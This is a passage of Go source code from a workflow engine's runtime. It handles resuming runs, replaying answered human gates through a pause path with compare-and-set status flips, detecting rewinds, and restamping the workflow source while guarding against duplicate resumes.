// runs without a flip and is not gated on the caller's contract.
func (e *Engine) gateReplayAllowed() bool {
	return e.expectedResumeStatus == ""
}

// replayAnsweredGate routes an answered gate's replay through the pause
// path. An in-process resume first flips the run back to
// paused_waiting_human — a compare-and-set on the status it read — and the
// pause path then claims it from there. The flip states NO error text — a
// transition into a non-failure status must not forge a failure message into
// Run.Error (every other non-failure CAS in the tree passes ""), and the
// replay rationale lives in the log line instead. If the replay then dies
// before the claim, the run parks paused_waiting_human with an honest empty
// Error the operator can retry, rather than a status note posing as the
// failure diagnosis. A delivery's resume is not flipped at all: the pause
// path claims it first (claimsFirst), from the status it read, and a run
// that never reads paused cannot be queued again under the replay's writes.
func (e *Engine) replayAnsweredGate(ctx context.Context, r *store.Run, replayAnswers, hostInputs map[string]any, preparedArtifacts *resumeArtifactState) error {
	runID := r.ID
	if e.logger != nil {
		e.logger.Info("runtime: run %q: answered human gate replay — reusing the recorded answer through the pause path (%s)", runID, r.Status)
	}
	if e.resumeCause == "" && r.Status.IsOperatorStopped() {
		// Resuming a run its operator paused or cancelled is the operator's
		// gesture, whatever gate it replays (ADR-184) — the cause the cloud's
		// trigger names for the same gesture. The flip below loses the status
		// that says so, so it is named before, for this resume alone.
		e.resumeCause = store.AttemptOperatorResume
		defer func() { e.resumeCause = "" }()
	}
	if !e.claimsFirst(r) {
		flipCtx, flipCancel := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
		changed, ferr := e.store.UpdateRunStatusIf(flipCtx, runID, store.RunStatusPausedWaitingHuman, "", []store.RunStatus{r.Status})
		flipCancel()
		if ferr != nil {
			return fmt.Errorf("runtime: flip %s to paused for gate replay: %w", runID, ferr)
		}
		if !changed {
			return fmt.Errorf("runtime: run %q changed status during gate replay; refusing duplicate resume", runID)
		}
		r.Status = store.RunStatusPausedWaitingHuman
	}
	return e.resumeFromPauseWithHostInputs(ctx, r, replayAnswers, hostInputs, preparedArtifacts)
}

// rewoundAfterAnswer reports whether the run's timeline carries a
// run_rewound event newer than answeredAt — the marker a rewind writes
// even when it predates the Run.LastRewindAt stamp, which is how the
// first resume under this engine recognises a run rewound by an older
// binary.
func (e *Engine) rewoundAfterAnswer(ctx context.Context, runID string, answeredAt time.Time) (bool, error) {
	events, err := e.store.LoadEvents(ctx, runID)
	if err != nil {
		return false, fmt.Errorf("runtime: load events of run %q: %w", runID, err)
	}
	for _, ev := range events {
		if ev.Type == store.EventRunRewound && ev.Timestamp.After(answeredAt) {
			return true, nil
		}
	}
	return false, nil
}

// restampWorkflowSource refreshes Run.WorkflowSource to the text this
// resume is about to execute.
//
// Without it, `rewind --auto` compares against the source as it was at
// the ORIGINAL launch, so every iteration re-reports the edits of the
// previous ones: the second rewind of a session drops three nodes where
// one was needed, the third more, and the cost grows monotonically —
// precisely the loop the feature exists to cheapen.
//
// The source is refreshed only when the engine holds a different value. A
// forced resume also persists its artifact-compatibility acknowledgement for
// the target revision; an ordinary unchanged resume still touches nothing.
// A format refusal stops the resume instead of executing against a successor.
func (e *Engine) restampWorkflowSource(ctx context.Context, r *store.Run) error {
	src, files := e.recordedSources()
	if r == nil {
		return nil
	}
	sourceChanged := src != "" && (src != r.WorkflowSource || !sameSourceFiles(files, r.WorkflowSources))
	recordArtifactCompatibility := e.forceResume && e.workflowHash != ""
	if !sourceChanged && !recordArtifactCompatibility {
		return nil
	}
	if sourceChanged {
		r.WorkflowSource = src
		// The unit's files follow the main, or go with it: a bot that is
		// one file again records none.
		r.WorkflowSources = files
		if e.workflowHash != "" {
			r.WorkflowHash = e.workflowHash
		}
	}
	if recordArtifactCompatibility {
		// A forced migration accepts one coherent target revision. Cloud
		// runners may know only its hash (the source text and file path are
		// intentionally absent). Clear any stale source in that case: keeping
		// revision A's text beside revision B's hash would make rewind --auto
		// diff against the wrong baseline. An empty source makes auto-rewind
		// fail safely while still allowing later resumes at the accepted hash.
		if src == "" && r.WorkflowHash != e.workflowHash {
			r.WorkflowSource = ""
			r.WorkflowSources = nil
		}
		r.WorkflowHash = e.workflowHash
		r.ArtifactCompatibilityRevision = e.workflowHash
	}
	// Re-read before writing. BOTH call sites run AFTER the resume CAS
	// flipped the run to `running` — and the claim helpers mutate their
	// OWN copy (UpdateRunStatusIf → loadRunRaw), never the caller's `r`,
	// which therefore still carries the pre-claim status. SaveRun writes
	// the whole document, so saving `r` verbatim would silently undo the
	// claim: the run persists as cancelled/paused_* for its entire
	// execution, the FinishedAt that the `running` transition
	// deliberately cleared comes back, and — worst — the
	// duplicate-resume guard falls, letting a second concurrent resume
	// claim the same run id and spawn a second engine on it. (The
	// Checkpoint is NOT part of that argument: a status transition never
	// destroys it — ADR-095 §5.)
	_, fresh, lerr := store.LoadRunWithValueFormat(ctx, e.store, r.ID)
	if lerr != nil {
		if isRunValueFormatRefusal(lerr) {
			return lerr
		}
		if e.logger != nil {
			e.logger.Warn("resume: re-stamp workflow source for %s: reload: %v", r.ID, lerr)
		}
		return nil
	}
	restamp := func(doc *store.Run) error {
		doc.WorkflowSource = r.WorkflowSource
		doc.WorkflowSources = r.WorkflowSources
		doc.WorkflowHash = r.WorkflowHash
		doc.ArtifactCompatibilityRevision = r.ArtifactCompatibilityRevision
		// Preserve every execution-context field from the freshly loaded
		// record. A resume-side authority may have updated that context after
		// the entry snapshot was read. A forced source migration owns only the
		// workflow revision, so patch that one field instead of replacing the
		// whole context with the stale entry copy.
		if recordArtifactCompatibility && doc.ExecutionContext != nil {
			doc.ExecutionContext = doc.ExecutionContext.Clone()
			doc.ExecutionContext.Workflow.WorkflowRevision = e.workflowHash
		}
		return nil
	}
	_ = restamp(fresh) // cannot fail: the error is saveRunOwned's signature
	if err := e.saveRunOwned(ctx, fresh, restamp); err != nil {
		if isRunValueFormatRefusal(err) {
			return err
		}
		if e.logger != nil {
			e.logger.Warn("resume: re-stamp workflow source for %s: %v", r.ID, err)
		}
	}
	return nil
}
